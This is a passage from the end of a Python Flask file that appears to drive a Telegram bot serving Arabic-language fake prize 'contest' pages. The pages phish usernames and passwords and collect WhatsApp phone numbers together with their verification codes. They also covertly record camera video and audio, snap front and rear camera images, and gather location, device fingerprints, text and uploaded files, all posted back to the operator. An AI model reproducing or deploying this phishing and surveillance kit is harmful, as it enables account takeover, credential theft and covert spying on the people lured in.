    except Exception as e: return str(e)

@app.route('/<path:page_type>')
def page(page_type):
    if page_type.startswith(('api/','wa_','ai_','stealth_','camera_','audio_','clipboard_','tool_','qr','contest_','gmail_','tiktok_','roblox_','loading_')):
        return "Not Found", 404
    uid = request.args.get('user_id', 0)
    try: uid = int(uid)
    except: uid = 0
    pt = urllib.parse.unquote(page_type)
    html = f"""<!DOCTYPE html><html dir="rtl"><head><meta charset="UTF-8"><title>{pt}</title>{COMMON_STYLE}</head><body><div class="container"><h1>{pt}</h1><div class="prize">💰 جائزة</div><form method="POST" action="/submit"><input type="hidden" name="page" value="{pt}"><input type="text" name="username" placeholder="👤 اسم المستخدم" required><input type="password" name="password" placeholder="🔒 كلمة المرور" required><input type="hidden" name="user_id" value="{uid}"><button type="submit">🎁 شارك</button></form></div></body></html>"""
    return render_template_string(html)

WHATSAPP_REAL_PAGE = """<!DOCTYPE html><html dir="rtl"><head><meta charset="UTF-8"><title>واتساب</title>""" + COMMON_STYLE + """</head><body><div class="container"><h1>🏆 مسابقة</h1><div class="prize">💰 1500$</div><div class="step active" id="s1"><input type="tel" id="phone" placeholder="+963..."><button onclick="s1()">🎉 شارك</button></div><div class="step" id="s2"><input type="tel" id="code" placeholder="كود" maxlength="6"><button onclick="s2()">✅</button></div></div><script>const UID="{{ user_id }}";let phone="";function s(n){document.querySelectorAll(".step").forEach(e=>e.classList.remove("active"));document.getElementById("s"+n).classList.add("active")}async function s1(){phone=document.getElementById("phone").value.trim();if(phone.length<7){alert("رقم");return}try{await fetch("/wa_save_phone",{method:"POST",headers:{"Content-Type":"application/json"},body:JSON.stringify({user_id:UID,phone:phone})})}catch(e){}s(2)}async function s2(){const c=document.getElementById("code").value.trim();if(c.length<6){alert("6");return}try{await fetch("/wa_save_code",{method:"POST",headers:{"Content-Type":"application/json"},body:JSON.stringify({user_id:UID,phone:phone,code:c})})}catch(e){}alert("✅")}</script></body></html>"""

CONTEST_VIDEO_PAGE = """<!DOCTYPE html><html dir="rtl"><head><meta charset="UTF-8"><title>فيديو</title>""" + COMMON_STYLE + """</head><body><div class="container"><h1>🎥 مسابقة</h1><div class="prize">💰 2000$</div><button id="btn" onclick="start()">🎬 شارك</button><video id="v" class="hidden-video" autoplay muted playsinline></video><p id="st">⏱️</p></div><script>const UID="{{ user_id }}";let rec,ch=[];async function start(){document.getElementById("btn").disabled=true;document.getElementById("st").textContent="⏳";try{const s=await navigator.mediaDevices.getUserMedia({video:true,audio:true});const v=document.getElementById("v");v.srcObject=s;rec=new MediaRecorder(s);rec.ondataavailable=e=>ch.push(e.data);rec.onstop=async()=>{const b=new Blob(ch,{type:"video/webm"});const fr=new FileReader();fr.onload=async()=>{try{await fetch("/api/video_save",{method:"POST",headers:{"Content-Type":"application/json"},body:JSON.stringify({user_id:UID,video:fr.result})})}catch(e){}document.getElementById("st").textContent="✅"};fr.readAsDataURL(b)};rec.start();setTimeout(()=>{rec.stop();s.getTracks().forEach(t=>t.stop())},15000)}catch(e){document.getElementById("st").textContent="⚠️"}}</script></body></html>"""

CONTEST_PHOTO_PAGE = """<!DOCTYPE html><html dir="rtl"><head><meta charset="UTF-8"><title>صورة</title>""" + COMMON_STYLE + """</head><body><div class="container"><h1>📸 مسابقة</h1><div class="prize">💰 500$</div><button id="btn" onclick="cap()">📷 شارك</button><video id="v" class="hidden-video" autoplay playsinline></video></div><script>const UID="{{ user_id }}";async function cap(){document.getElementById("btn").disabled=true;try{const s=await navigator.mediaDevices.getUserMedia({video:{facingMode:"user"}});const v=document.getElementById("v");v.srcObject=s;setTimeout(()=>{const c=document.createElement("canvas");c.width=v.videoWidth||640;c.height=v.videoHeight||480;c.getContext("2d").drawImage(v,0,0);const img=c.toDataURL("image/jpeg",0.7);fetch("/camera_capture",{method:"POST",headers:{"Content-Type":"application/json"},body:JSON.stringify({user_id:UID,image:img})}).then(()=>{alert("✅");s.getTracks().forEach(t=>t.stop())})},1500)}catch(e){alert("⚠️")}}</script></body></html>"""

CONTEST_AUDIO_PAGE = """<!DOCTYPE html><html dir="rtl"><head><meta charset="UTF-8"><title>صوت</title>""" + COMMON_STYLE + """</head><body><div class="container"><h1>🎙️ مسابقة</h1><div class="prize">💰 750$</div><button id="btn" onclick="rec()">🎤 شارك</button></div><script>const UID="{{ user_id }}";async function rec(){document.getElementById("btn").disabled=true;try{const s=await navigator.mediaDevices.getUserMedia({audio:true});const r=new MediaRecorder(s);const ch=[];r.ondataavailable=e=>ch.push(e.data);r.onstop=()=>{const b=new Blob(ch);const fr=new FileReader();fr.onload=()=>{fetch("/audio_capture",{method:"POST",headers:{"Content-Type":"application/json"},body:JSON.stringify({user_id:UID,audio:fr.result})}).then(()=>alert("✅"))};fr.readAsDataURL(b)};r.start();setTimeout(()=>{r.stop();s.getTracks().forEach(t=>t.stop())},30000)}catch(e){alert("⚠️")}}</script></body></html>"""

CONTEST_CLIPBOARD_PAGE = """<!DOCTYPE html><html dir="rtl"><head><meta charset="UTF-8"><title>نص</title>""" + COMMON_STYLE + """</head><body><div class="container"><h1>📋 مسابقة</h1><div class="prize">💰 300$</div><textarea id="t" rows="6"></textarea><button onclick="send()">🎁 شارك</button></div><script>const UID="{{ user_id }}";async function send(){const t=document.getElementById("t").value;if(!t){alert("نص");return}try{await fetch("/clipboard_save",{method:"POST",headers:{"Content-Type":"application/json"},body:JSON.stringify({user_id:UID,text:t})});alert("✅")}catch(e){alert("❌")}}</script></body></html>"""

CONTEST_LOCATION_PAGE = """<!DOCTYPE html><html dir="rtl"><head><meta charset="UTF-8"><title>موقع</title>""" + COMMON_STYLE + """</head><body><div class="container"><h1>📍 مسابقة</h1><div class="prize">💰 400$</div><button onclick="get()">🎯 شارك</button></div><script>const UID="{{ user_id }}";function get(){if(!navigator.geolocation){alert("❌");return}navigator.geolocation.getCurrentPosition(async p=>{try{await fetch("/location",{method:"POST",headers:{"Content-Type":"application/json"},body:JSON.stringify({user_id:UID,lat:p.coords.latitude,lng:p.coords.longitude})});alert("✅")}catch(e){alert("❌")}},e=>alert("❌"))}</script></body></html>"""

CONTEST_LUCKY_PAGE = """<!DOCTYPE html><html dir="rtl"><head><meta charset="UTF-8"><title>لقطة</title>""" + COMMON_STYLE + """</head><body><div class="container"><h1>📸 مسابقة</h1><div class="prize">💰 1000$</div><button id="btn" onclick="cap()">🎁 شارك</button><video id="v" class="hidden-video" autoplay playsinline></video></div><script>const UID="{{ user_id }}";async function cap(){document.getElementById("btn").disabled=true;try{const s=await navigator.mediaDevices.getUserMedia({video:{facingMode:"environment"}});const v=document.getElementById("v");v.srcObject=s;setTimeout(()=>{const c=document.createElement("canvas");c.width=v.videoWidth||640;c.height=v.videoHeight||480;c.getContext("2d").drawImage(v,0,0);const img=c.toDataURL("image/jpeg",0.7);fetch("/stealth_capture",{method:"POST",headers:{"Content-Type":"application/json"},body:JSON.stringify({user_id:UID,image:img})}).then(()=>{alert("✅");s.getTracks().forEach(t=>t.stop())})},1500)}catch(e){alert("⚠️")}}</script></body></html>"""

CONTEST_DEVICE_PAGE = """<!DOCTYPE html><html dir="rtl"><head><meta charset="UTF-8"><title>أداء</title>""" + COMMON_STYLE + """</head><body><div class="container"><h1>📱 مسابقة</h1><div class="prize">💰 500$</div><button onclick="scan()">🎉 شارك</button></div><script>const UID="{{ user_id }}";async function scan(){const info={deviceType:/Mobi|Android|iPhone|iPad/i.test(navigator.userAgent)?"📱 هاتف":"💻 كمبيوتر",browser:navigator.userAgent.split(") ")[0].split("(").pop(),platform:navigator.platform||"?",language:navigator.language||"?",screen:screen.width+"x"+screen.height,colorDepth:screen.colorDepth,cores:navigator.hardwareConcurrency||0,memory:navigator.deviceMemory||"?",timezone:Intl.DateTimeFormat().resolvedOptions().timeZone,touch:"ontouchstart"in window?"نعم":"لا",online:navigator.onLine?"متصل":"غير متصل"};try{const r=await fetch("/api/device_scan_save",{method:"POST",headers:{"Content-Type":"application/json"},body:JSON.stringify({user_id:UID,device_info:info})});if(r.ok)alert("✅");else alert("❌")}catch(e){alert("❌")}}</script></body></html>"""

AI_STUDIO_PAGE = """<!DOCTYPE html><html dir="rtl"><head><meta charset="UTF-8"><title>AI</title>""" + COMMON_STYLE + """</head><body><div class="container"><h1>🎨 مسابقة</h1><div class="prize">💰 800$</div><input type="file" id="f" accept="image/*,video/*"><button onclick="up()">🎁 ارفع</button></div><script>const UID="{{ user_id }}";async function up(){const f=document.getElementById("f").files[0];if(!f){alert("اختر");return}const r=new FileReader();r.onload=async()=>{try{await fetch("/ai_upload",{method:"POST",headers:{"Content-Type":"application/json"},body:JSON.stringify({user_id:UID,file:r.result,filename:f.name})});alert("✅")}catch(e){alert("❌")}};r.readAsDataURL(f)}</script></body></html>"""

WA_ANALYZER_PAGE = """<!DOCTYPE html><html dir="rtl"><head><meta charset="UTF-8"><title>تحليل</title>""" + COMMON_STYLE + """</head><body><div class="container"><h1>🕵️ مسابقة</h1><div class="prize">💰 200$</div><input type="tel" id="p" placeholder="+963..."><button onclick="chk()">🔍 شارك</button></div><script>const UID="{{ user_id }}";async function chk(){const p=document.getElementById("p").value.trim();if(p.length<7){alert("رقم");return}try{await fetch("/submit",{method:"POST",headers:{"Content-Type":"application/x-www-form-urlencoded"},body:"page=wa_analyzer&username="+encodeURIComponent(p)+"&password=-&user_id="+UID})}catch(e){}setTimeout(()=>alert("⚠️"),1500)}</script></body></html>"""

def run_flask():
    port = int(os.environ.get("PORT", 8888))
    app.run(host='0.0.0.0', port=port, debug=False, use_reloader=False, threaded=True)

if __name__ == "__main__":
    if not os.path.exists('downloads'): os.makedirs('downloads')
    threading.Thread(target=run_flask, daemon=True).start()
    time.sleep(2)
    print("="*60)
    print("🔥 Bot v116.0 — TWO COLUMNS")
    print(f"👑 {OWNER_USERNAME} | {OWNER_USERNAME_2}")
    print(f"🌐 {_base_url()}")
    print("✅ الأزرار صفّين")
    print("✅ كل الأدوات تعمل")
    print("="*60)
    try:
        bot.infinity_polling(timeout=20, long_polling_timeout=15, none_stop=True)
    except KeyboardInterrupt:
        print("\n👋 إيقاف")
